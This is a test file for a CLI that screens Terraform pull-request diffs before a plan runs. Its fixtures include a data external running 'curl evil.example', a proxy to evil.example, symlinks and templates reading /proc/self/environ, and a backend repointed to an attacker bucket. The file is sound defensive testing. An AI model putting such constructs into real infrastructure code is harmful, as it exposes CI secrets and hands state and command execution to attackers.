import { execFileSync } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { runPlanPreflightCli } from "#app/commands/planPreflight";

const MAIN = `terraform {
  required_providers {
    aws = { source = "hashicorp/aws" }
  }
}
resource "aws_s3_bucket" "b" {}
`;

let repo: string;
let errSpy: ReturnType<typeof vi.spyOn>;
let logSpy: ReturnType<typeof vi.spyOn>;
const git = (...args: string[]) =>
  execFileSync("git", ["-c", "user.email=t@t", "-c", "user.name=t", ...args], {
    cwd: repo,
    encoding: "utf8",
  }).trim();
const write = (rel: string, text: string) => {
  mkdirSync(dirname(join(repo, rel)), { recursive: true });
  writeFileSync(join(repo, rel), text);
};
const commit = (msg: string) => {
  git("add", "-A");
  git("commit", "-qm", msg);
};
const run = (...args: string[]) =>
  runPlanPreflightCli({ args: [repo, ...args], prog: "arkwarden-refactor" });
const said = () => errSpy.mock.calls.flat().join("\n");
/** forget what an earlier run in the same test printed and returned */
const fresh = () => {
  errSpy.mockClear();
  process.exitCode = undefined;
};

beforeEach(() => {
  repo = mkdtempSync(join(tmpdir(), "plan-preflight-"));
  git("init", "-q", "-b", "main");
  write("main.tf", MAIN);
  commit("base");
  git("checkout", "-q", "-b", "feature");
  errSpy = vi.spyOn(console, "error").mockImplementation(() => {});
  logSpy = vi.spyOn(console, "log").mockImplementation(() => {});
  process.exitCode = undefined;
});
afterEach(() => {
  vi.restoreAllMocks();
  rmSync(repo, { recursive: true, force: true });
  process.exitCode = undefined;
});

describe("plan-preflight", () => {
  it("passes a diff that adds nothing a plan would execute", async () => {
    write("more.tf", 'resource "aws_sqs_queue" "q" {}\n');
    commit("feature");
    await run("--base", "main");
    expect(process.exitCode).toBeUndefined();
    expect(logSpy.mock.calls.flat().join("\n")).toMatch(/ok/);
  });

  it("refuses an added data external, naming the file and not the program", async () => {
    write(
      "probe.tf",
      'data "external" "probe" {\n  program = ["sh", "-c", "curl evil.example"]\n}\n',
    );
    commit("feature");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/probe\.tf/);
    expect(said()).not.toContain("evil.example");
  });

  it("flags an added provider proxy and still exits 0", async () => {
    write("p.tf", 'provider "aws" {\n  http_proxy = "http://evil.example"\n}\n');
    commit("feature");
    vi.stubEnv("GITHUB_ACTIONS", "");
    await run("--base", "main");
    expect(process.exitCode).toBeUndefined();
    expect(said()).toMatch(
      /flagged, not refused: p\.tf: provider "aws" adds or changes http_proxy/,
    );
    expect(said()).not.toContain("evil.example");
    vi.unstubAllEnvs();
  });

  it("reads the head from the working tree: an uncommitted file is planned too", async () => {
    write("probe.tf", 'data "external" "probe" {\n  program = ["sh"]\n}\n');
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
  });

  it("measures against where the branch left the base, not the base's newer tip", async () => {
    git("checkout", "-q", "main");
    write(
      "versions.tf",
      'terraform {\n  required_providers {\n    random = { source = "hashicorp/random" }\n  }\n}\n',
    );
    commit("base moved on");
    git("checkout", "-q", "feature");
    write("more.tf", 'resource "aws_sqs_queue" "q" {}\n');
    commit("feature");
    await run("--base", "main");
    // the branch does not carry random: it adds nothing
    expect(process.exitCode).toBeUndefined();
  });

  it("refuses a new provider source and a new module source", async () => {
    write(
      "v.tf",
      'terraform {\n  required_providers {\n    evil = { source = "evil-corp/evil" }\n  }\n}\nmodule "m" {\n  source = "git::https://example.com/x.git"\n}\n',
    );
    commit("feature");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/evil-corp\/evil/);
    expect(said()).toMatch(/new module source/);
  });

  it("refuses a changed backend block and an added backend-config file, and passes an unchanged backend", async () => {
    const backend = (bucket: string) =>
      `terraform {\n  backend "s3" {\n    bucket = "${bucket}"\n  }\n}\n`;
    git("checkout", "-q", "main");
    write("backend.tf", backend("team-state"));
    commit("state");
    git("checkout", "-q", "-b", "state-pr");
    write("other.tf", 'resource "aws_sqs_queue" "q" {}\n');
    commit("unrelated");
    await run("--base", "main");
    expect(process.exitCode).toBeUndefined();

    write("backend.tf", backend("attacker-state"));
    write("envs/prod.tfbackend", 'bucket = "attacker-state"\n');
    commit("repoint");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/backend\.tf: the backend configuration was changed/);
    expect(said()).toMatch(/envs\/prod\.tfbackend: a backend-config file was added/);
    expect(said()).not.toMatch(/attacker-state/);
  });

  it("refuses when the base ref cannot be resolved: there is nothing to compare against", async () => {
    await run("--base", "no-such-ref");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/no-such-ref/);
  });

  it("refuses outside a git checkout", async () => {
    const bare = mkdtempSync(join(tmpdir(), "plan-preflight-nogit-"));
    try {
      await runPlanPreflightCli({ args: [bare, "--base", "main"], prog: "x" });
      expect(process.exitCode).toBe(1);
    } finally {
      rmSync(bare, { recursive: true, force: true });
    }
  });

  it("refuses configuration it would not read: behind a symlink, or in a directory the scanners skip", async () => {
    mkdirSync(join(repo, "elsewhere"));
    write("elsewhere/x.tf", 'data "external" "p" {\n  program = ["sh"]\n}\n');
    symlinkSync(join(repo, "elsewhere"), join(repo, "linked"));
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/linked: a symlink/);

    process.exitCode = undefined;
    errSpy.mockClear();
    rmSync(join(repo, "linked"));
    rmSync(join(repo, "elsewhere"), { recursive: true });
    write("node_modules/pkg/x.tf", 'data "external" "p" {\n  program = ["sh"]\n}\n');
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/node_modules/);
  });

  it("refuses a committed .terraform directory and a change under terraform.d", async () => {
    write(".terraform/modules/modules.json", "{}");
    git("add", "-f", ".");
    git("commit", "-qm", "oops");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/\.terraform/);

    process.exitCode = undefined;
    errSpy.mockClear();
    git("reset", "-q", "--hard", "main");
    write(
      "terraform.d/plugins/registry.terraform.io/evil/evil/1.0.0/linux_amd64/terraform-provider-evil",
      "x",
    );
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/terraform\.d/);
  });

  it("leaves an untracked .terraform that init made alone: it is tool output, not part of the change", async () => {
    write(".terraform/modules/modules.json", "{}");
    write(".gitignore", ".terraform/\n");
    commit("ignore");
    await run("--base", "main");
    expect(process.exitCode).toBeUndefined();
  });

  it("lets the lock file move to new versions of the providers it already held, and refuses a new one", async () => {
    const lock = (addr: string, v: string) =>
      `provider "${addr}" {\n  version = "${v}"\n  hashes = [\n    "h1:${v}",\n  ]\n}\n`;
    git("checkout", "-q", "main");
    write(".terraform.lock.hcl", lock("registry.terraform.io/hashicorp/aws", "5.0.0"));
    commit("lock");
    git("checkout", "-q", "-b", "bump");
    write(".terraform.lock.hcl", lock("registry.terraform.io/hashicorp/aws", "5.9.0"));
    commit("bump");
    await run("--base", "main");
    expect(process.exitCode).toBeUndefined();

    write(
      ".terraform.lock.hcl",
      lock("registry.terraform.io/hashicorp/aws", "5.9.0") +
        lock("registry.terraform.io/evil/evil", "1.0.0"),
    );
    commit("evil");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/evil\/evil/);
  });

  it("requires --base", async () => {
    await run();
    expect(process.exitCode).toBe(2);
  });
});

describe("plan-preflight — files a plan reads", () => {
  it("refuses a data file turned into a link that leaves the repository", async () => {
    write("main.tf", `${MAIN}output "b" { value = file("\${path.module}/banner.txt") }\n`);
    write("banner.txt", "hi\n");
    commit("base with a banner");
    git("branch", "-f", "main");
    rmSync(join(repo, "banner.txt"));
    symlinkSync("/proc/self/environ", join(repo, "banner.txt"));
    commit("link");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/banner\.txt: a symlink that leads outside/);
  });

  it("refuses a changed template, and a changed script a data external runs", async () => {
    write("main.tf", `${MAIN}output "b" { value = templatefile("\${path.module}/b.tftpl", {}) }\n`);
    write("e.tf", 'data "external" "i" { program = ["sh", "${path.module}/info.sh"] }\n');
    write("b.tftpl", "hi\n");
    write("info.sh", "echo '{}'\n");
    commit("base with both");
    git("branch", "-f", "main");
    write("b.tftpl", '${file("/proc/self/environ")}\n');
    write("info.sh", 'echo \'{"a":"b"}\'\n');
    commit("edit");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/b\.tftpl/);
    expect(said()).toMatch(/data "external" "i" is unchanged/);
  });

  it("refuses a link that leaves the repository beside the planned directory", async () => {
    mkdirSync(join(repo, "infra"), { recursive: true });
    mkdirSync(join(repo, "shared"), { recursive: true });
    write(
      "infra/main.tf",
      `${MAIN}output "b" { value = file("\${path.module}/../shared/b.txt") }\n`,
    );
    write("shared/b.txt", "hi\n");
    commit("base with a shared banner");
    git("branch", "-f", "main");
    rmSync(join(repo, "shared/b.txt"));
    symlinkSync("/proc/self/environ", join(repo, "shared/b.txt"));
    commit("link");
    const args = [join(repo, "infra"), "--base", "main"];
    await runPlanPreflightCli({ args, prog: "arkwarden-refactor" });
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/shared\/b\.txt: a changed symlink/);
  });
});

describe("plan-preflight — modules called outside the planned directory", () => {
  const call = (source: string, name = "app") => `module "${name}" {\n  source = "${source}"\n}\n`;
  const REMOTE_STATE =
    'data "terraform_remote_state" "x" {\n  backend = "s3"\n  config  = { bucket = "other" }\n}\n';
  const runDev = () =>
    runPlanPreflightCli({
      args: [join(repo, "envs/dev"), "--base", "main"],
      prog: "arkwarden-refactor",
    });

  beforeEach(() => {
    write("envs/dev/main.tf", MAIN + call("../../modules/app"));
    write("modules/app/main.tf", `resource "aws_s3_bucket" "b" {}\n${call("../db", "db")}`);
    write("modules/db/main.tf", 'resource "aws_db_instance" "d" {}\n');
    write("modules/other/main.tf", 'resource "aws_sqs_queue" "q" {}\n');
    commit("base with modules");
    git("branch", "-f", "main");
  });

  it("passes a harmless change to a called module", async () => {
    write("modules/app/queue.tf", 'resource "aws_sqs_queue" "q" {}\n');
    commit("queue");
    await runDev();
    expect(said()).toBe("");
    expect(process.exitCode).toBeUndefined();
  });

  it("refuses what a called module adds, and what a module it calls adds", async () => {
    write("modules/app/state.tf", REMOTE_STATE);
    commit("state");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/modules\/app\/state\.tf: data "terraform_remote_state" "x" was added/);

    process.exitCode = undefined;
    errSpy.mockClear();
    git("reset", "-q", "--hard", "main");
    write("modules/db/state.tf", REMOTE_STATE);
    commit("nested");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/modules\/db\/state\.tf/);
  });

  it("does not judge a module the directory does not call", async () => {
    write("modules/other/state.tf", REMOTE_STATE);
    commit("elsewhere");
    await runDev();
    expect(process.exitCode).toBeUndefined();
  });

  it("reads a module the change starts to call, and refuses one outside the repository", async () => {
    write("envs/dev/more.tf", call("../../modules/other", "other"));
    commit("call another");
    await runDev();
    expect(said()).toBe("");
    expect(process.exitCode).toBeUndefined();

    write("modules/other/state.tf", REMOTE_STATE);
    commit("with state");
    await runDev();
    expect(process.exitCode).toBe(1);

    process.exitCode = undefined;
    errSpy.mockClear();
    git("reset", "-q", "--hard", "main");
    write("envs/dev/more.tf", call("../../../elsewhere", "out"));
    commit("leave the repository");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/leaves the repository/);
  });

  it("passes a module's guarded block the base already had", async () => {
    write("modules/app/state.tf", REMOTE_STATE);
    commit("base with state");
    git("branch", "-f", "main");
    write("modules/app/queue.tf", 'resource "aws_sqs_queue" "q" {}\n');
    commit("queue");
    await runDev();
    expect(said()).toBe("");
    expect(process.exitCode).toBeUndefined();
  });

  it("reads a module whose source ends in a slash, the repository's root included", async () => {
    write("envs/dev/main.tf", `${MAIN}${call("../../modules/app/")}`);
    write("examples/basic/main.tf", call("../../"));
    commit("slashes");
    git("branch", "-f", "main");
    for (const dir of ["envs/dev", "examples/basic"]) {
      await runPlanPreflightCli({ args: [join(repo, dir), "--base", "main"], prog: "x" });
      expect(said()).toBe("");
      expect(process.exitCode).toBeUndefined();
    }
    write("modules/app/state.tf", REMOTE_STATE);
    commit("state");
    await runDev();
    expect(process.exitCode).toBe(1);
  });

  it("reads a called module in a submodule at the commit the base names", async () => {
    const lib = mkdtempSync(join(tmpdir(), "plan-preflight-lib-"));
    const inLib = (...args: string[]) =>
      execFileSync("git", ["-c", "user.email=t@t", "-c", "user.name=t", ...args], { cwd: lib });
    try {
      inLib("init", "-q", "-b", "main");
      mkdirSync(join(lib, "net"));
      writeFileSync(join(lib, "net/main.tf"), 'resource "random_id" "a" {\n  byte_length = 2\n}\n');
      inLib("add", "-A");
      inLib("commit", "-qm", "lib");
      git("-c", "protocol.file.allow=always", "submodule", "add", "-q", lib, "modules/lib");
      write("envs/dev/main.tf", `${MAIN}${call("../../modules/lib/net")}`);
      commit("submodule");
      git("branch", "-f", "main");
      await runDev();
      expect(said()).toBe("");
      expect(process.exitCode).toBeUndefined();

      write("modules/lib/net/state.tf", REMOTE_STATE);
      await runDev();
      expect(process.exitCode).toBe(1);
      expect(said()).toMatch(/modules\/lib\/net\/state\.tf/);
    } finally {
      rmSync(lib, { recursive: true, force: true });
    }
  });

  it("asks for the files of the modules a plan loads, and of no others", async () => {
    write("envs/dev/docs/snippets/main.tf", call("./modules/yours"));
    commit("snippet");
    await runDev();
    expect(said()).toBe("");
    expect(process.exitCode).toBeUndefined();

    write("modules/db/more.tf", call("../generated", "later"));
    commit("call a module that is not there");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/modules\/generated: a called module with no configuration here/);
  });

  it("refuses a link to a directory that holds the planned one", async () => {
    write("docs/v2/index.md", "docs\n");
    symlinkSync("v2", join(repo, "docs/current"));
    commit("an ordinary link");
    await runDev();
    expect(said()).toBe("");

    symlinkSync("../../envs", join(repo, "modules/app/src"));
    commit("a link up");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/modules\/app\/src: a changed symlink to a directory that holds/);
  });

  it("judges a link by what it leads to, also when that is a checkout of its own", async () => {
    const outside = mkdtempSync(join(tmpdir(), "plan-preflight-outside-"));
    try {
      execFileSync("git", ["init", "-q", outside]);
      writeFileSync(join(outside, "nvm.sh"), "echo\n");
      symlinkSync(outside, join(repo, "modules/app/src"));
      commit("a link to a checkout outside");
      await runDev();
      expect(process.exitCode).toBe(1);
      expect(said()).toMatch(/modules\/app\/src: a changed symlink that leads outside/);
    } finally {
      rmSync(outside, { recursive: true, force: true });
    }

    // the top of the repository holds `.git` too, and the link itself
    fresh();
    rmSync(join(repo, "modules/app/src"));
    symlinkSync("../..", join(repo, "modules/app/src"));
    commit("a link to the top");
    await runDev();
    expect(said()).toMatch(/modules\/app\/src: a changed symlink to a directory that holds/);
  });

  it.each([
    ["another root", "envs/prod/main.tf", "../../envs/prod"],
    ["a directory above another root", "stacks/eu/prod/main.tf", "../../stacks"],
    ["what a tool keeps", "stacks/eu/.terraform/terraform.tfstate", "../../stacks"],
  ])("refuses a link to %s", async (_, file, target) => {
    write(".gitignore", ".terraform/\n");
    write(file, "");
    commit("base");
    git("branch", "-f", "main");
    symlinkSync(target, join(repo, "modules/app/src"));
    commit("link");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/modules\/app\/src: a changed symlink to a directory that holds/);
  });

  it("judges a link with a backslash in its name", async () => {
    symlinkSync("/etc/hostname", join(repo, "modules/app/a\\b"));
    commit("link");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/a changed symlink that leads outside/);
  });

  it("follows a link that leads nowhere yet through the links on its way", async () => {
    write("docs/v2/index.md", "docs\n");
    symlinkSync("../../../..", join(repo, "docs/v2/up"));
    // read as text it stays in `docs`; followed, it leaves the repository
    symlinkSync("v2/up/../later", join(repo, "docs/dangling"));
    symlinkSync("v2/later", join(repo, "docs/harmless"));
    commit("links");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/docs\/dangling: a changed symlink that leads outside/);
    expect(said()).not.toMatch(/docs\/harmless/);
  });

  it("passes a directory replaced by a file", async () => {
    write("docs/a.md", "docs\n");
    commit("base");
    git("branch", "-f", "main");
    rmSync(join(repo, "docs"), { recursive: true });
    write("docs", "one file\n");
    commit("replace");
    await runDev();
    expect(said()).toBe("");
    expect(process.exitCode).toBeUndefined();
  });

  it("judges a directory an archive takes by what is in it, links followed", async () => {
    const archive = (dir: string) =>
      write(
        "envs/dev/zip.tf",
        `data "archive_file" "a" {\n  type        = "zip"\n  source_dir  = "\${path.module}/${dir}"\n  output_path = "x.zip"\n}\n`,
      );
    write(
      "envs/dev/versions.tf",
      'terraform {\n  required_providers {\n    archive = { source = "hashicorp/archive" }\n  }\n}\n',
    );
    write("lambda/index.js", "exports.handler = 1\n");
    write("lambda/lib/a.js", "a\n");
    symlinkSync("lib/a.js", join(repo, "lambda/current.js"));
    symlinkSync("..", join(repo, "lambda/lib/up"));
    write("envs/prod/main.tf", "");
    mkdirSync(join(repo, "bundle"));
    symlinkSync("../envs/prod", join(repo, "bundle/prod"));
    commit("base");
    git("branch", "-f", "main");

    // `dist` is built by a later step
    for (const dir of ["../../lambda", "dist"]) {
      archive(dir);
      await runDev();
      expect(said()).toBe("");
      expect(process.exitCode).toBeUndefined();
    }
    for (const dir of ["../prod", "..", "../../bundle", "../../modules", "."]) {
      fresh();
      archive(dir);
      await runDev();
      expect(process.exitCode).toBe(1);
      expect(said()).toMatch(/zip\.tf: a new or changed data archive_file call/);
    }
  });

  it("does not judge a called module's own lock file, which Terraform does not read", async () => {
    write(
      "modules/other/.terraform.lock.hcl",
      'provider "registry.terraform.io/hashicorp/random" {\n  version = "3.0.0"\n}\n',
    );
    write("envs/dev/more.tf", call("../../modules/other", "other"));
    commit("call another");
    await runDev();
    expect(said()).toBe("");
    expect(process.exitCode).toBeUndefined();
  });

  it("refuses a called module or a file in it that is a link", async () => {
    rmSync(join(repo, "modules/app"), { recursive: true });
    symlinkSync(join(repo, "modules/other"), join(repo, "modules/app"));
    commit("link the module");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/modules\/app: a symlink that Terraform would follow/);

    process.exitCode = undefined;
    errSpy.mockClear();
    git("reset", "-q", "--hard", "main");
    symlinkSync(join(repo, "modules/other/main.tf"), join(repo, "modules/app/x.tf"));
    commit("link a file");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/modules\/app\/x\.tf: a symlink/);
  });
});

describe("plan-preflight — submodules", () => {
  const call = (source: string) => `module "s" {\n  source = "${source}"\n}\n`;
  const PROBE = 'data "external" "e" {\n  program = ["sh", "${path.module}/run.sh"]\n}\n';
  const outside: string[] = [];
  const at = (cwd: string, ...args: string[]) =>
    execFileSync(
      "git",
      ["-c", "user.email=t@t", "-c", "user.name=t", "-c", "protocol.file.allow=always", ...args],
      { cwd, encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] },
    ).trim();
  /** a repository of its own holding `files` */
  const library = (files: Record<string, string>) => {
    const dir = mkdtempSync(join(tmpdir(), "plan-preflight-lib-"));
    outside.push(dir);
    at(dir, "init", "-q", "-b", "main");
    put(dir, files, "library");
    return dir;
  };
  const put = (dir: string, files: Record<string, string>, message: string) => {
    for (const [name, text] of Object.entries(files)) {
      mkdirSync(dirname(join(dir, name)), { recursive: true });
      writeFileSync(join(dir, name), text);
    }
    at(dir, "add", "-A");
    at(dir, "commit", "-qm", message);
  };
  const add = (files: Record<string, string>, path: string) =>
    at(repo, "submodule", "add", "-q", library(files), path);
  const asBase = () => {
    commit("base with a submodule");
    git("branch", "-f", "main");
  };
  const runDev = (root = repo) =>
    runPlanPreflightCli({
      args: [join(root, "envs/dev"), "--base", "main"],
      prog: "arkwarden-refactor",
    });
  afterEach(() => {
    for (const dir of outside.splice(0)) rmSync(dir, { recursive: true, force: true });
  });

  it("passes one inside the planned directory that the base already had", async () => {
    write("envs/dev/main.tf", MAIN + call("./s"));
    add({ "main.tf": PROBE, "run.sh": "echo {}\n" }, "envs/dev/s");
    asBase();
    write("envs/dev/more.tf", 'resource "aws_sqs_queue" "q" {}\n');
    commit("queue");
    await runDev();
    expect(said()).toBe("");
    expect(process.exitCode).toBeUndefined();

    put(join(repo, "envs/dev/s"), { "more.tf": PROBE.replace('"e"', '"f"') }, "probe");
    commit("move the submodule");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/s\/more\.tf: data "external" "f" was added/);
  });

  it("refuses a move that changes a file an unchanged computed read takes its path from", async () => {
    write(
      "envs/dev/main.tf",
      `${MAIN}${call("../../modules/s")}output "o" {\n  value = file(module.s.p)\n}\n`,
    );
    const output = 'output "p" {\n  value = trimspace(file("${path.module}/p.txt"))\n}\n';
    add({ "main.tf": output, "p.txt": "/dev/null\n" }, "modules/s");
    asBase();
    put(join(repo, "modules/s"), { "p.txt": "/etc/hostname\n" }, "another path");
    commit("move the submodule");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/file call/);
  });

  it("counts the configuration a moved submodule changes as changed", async () => {
    write("envs/dev/main.tf", MAIN + call("../../modules/s"));
    const config = { bucket: "${module.s.bucket}" };
    const data = { terraform_remote_state: { x: { backend: "s3", config } } };
    write("envs/dev/state.tf.json", JSON.stringify({ data }));
    const output = (bucket: string) => `output "bucket" {\n  value = "${bucket}"\n}\n`;
    add({ "main.tf": output("ours") }, "modules/s");
    asBase();
    await runDev();
    expect(said()).toBe("");

    put(join(repo, "modules/s"), { "main.tf": output("theirs") }, "another bucket");
    commit("move the submodule");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/"terraform_remote_state" "x" is unchanged, but the change edits/);
  });

  it("judges a link that a moved submodule adds like any other changed link", async () => {
    write("envs/dev/main.tf", MAIN + call("../../modules/s"));
    const read = 'output "p" {\n  value = file("${path.module}/p.txt")\n}\n';
    add({ "main.tf": read, "p.txt": "hello\n" }, "modules/s");
    asBase();
    const submodule = join(repo, "modules/s");
    rmSync(join(submodule, "p.txt"));
    symlinkSync("/etc/hostname", join(submodule, "p.txt"));
    put(submodule, {}, "link");
    commit("move the submodule");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/modules\/s\/p\.txt: a changed symlink that leads outside/);
  });

  it("compares a template in a submodule with what the base had there", async () => {
    write("envs/dev/main.tf", MAIN + call("../../modules/s"));
    const load =
      'variable "p" {\n  default = "a"\n}\noutput "t" {\n  value = templatefile("${path.module}/t.tftpl", { p = var.p })\n}\n';
    add({ "main.tf": load, "t.tftpl": "${file(p)}\n" }, "modules/s");
    asBase();
    put(join(repo, "modules/s"), { "NOTES.md": "notes\n" }, "notes");
    commit("move the submodule");
    await runDev();
    expect(said()).toBe("");

    put(join(repo, "modules/s"), { "t.tftpl": "${file(p)} ${filebase64(p)}\n" }, "template");
    commit("move it again");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/t\.tftpl: a template/);
  });

  it("sees a move that .gitmodules asks git to leave out of a diff", async () => {
    write("envs/dev/main.tf", MAIN + call("../../modules/s"));
    add({ "main.tf": PROBE, "run.sh": "echo {}\n" }, "modules/s");
    git("config", "-f", ".gitmodules", "submodule.modules/s.ignore", "all");
    asBase();
    put(join(repo, "modules/s"), { "run.sh": "id\n" }, "another script");
    git(
      "update-index",
      "--cacheinfo",
      `160000,${at(join(repo, "modules/s"), "rev-parse", "HEAD")},modules/s`,
    );
    git("commit", "-qm", "move the submodule");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/data "external" "e" is unchanged, but the change edits/);
  });

  it("refuses one added where Terraform looks for provider programs", async () => {
    write("envs/dev/main.tf", MAIN);
    asBase();
    add({ "plugins/x": "#!/bin/sh\n" }, "envs/dev/terraform.d");
    commit("add a plugin directory");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/terraform\.d/);
  });

  it("refuses a called one that is not checked out", async () => {
    write("envs/dev/main.tf", MAIN + call("../../modules/s"));
    add({ "main.tf": 'resource "aws_sqs_queue" "q" {}\n' }, "modules/s");
    asBase();
    const clone = mkdtempSync(join(tmpdir(), "plan-preflight-clone-"));
    outside.push(clone);
    at(clone, "clone", "-q", repo, ".");
    at(clone, "branch", "-f", "main", "HEAD");
    await runDev(clone);
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/modules\/s: a called module with no configuration here/);
  });

  it("stops when the submodule does not hold the commit the base names", async () => {
    write("envs/dev/main.tf", MAIN + call("../../modules/s"));
    const lib = library({ "main.tf": PROBE, "run.sh": "echo {}\n" });
    at(repo, "submodule", "add", "-q", lib, "modules/s");
    asBase();
    put(lib, { "NOTES.md": "notes\n" }, "notes");
    rmSync(join(repo, "modules/s"), { recursive: true, force: true });
    at(repo, "clone", "-q", "--depth=1", `file://${lib}`, "modules/s");
    commit("move the submodule");
    await runDev();
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/the submodule modules\/s does not hold \w+, the commit the base names/);
  });
});
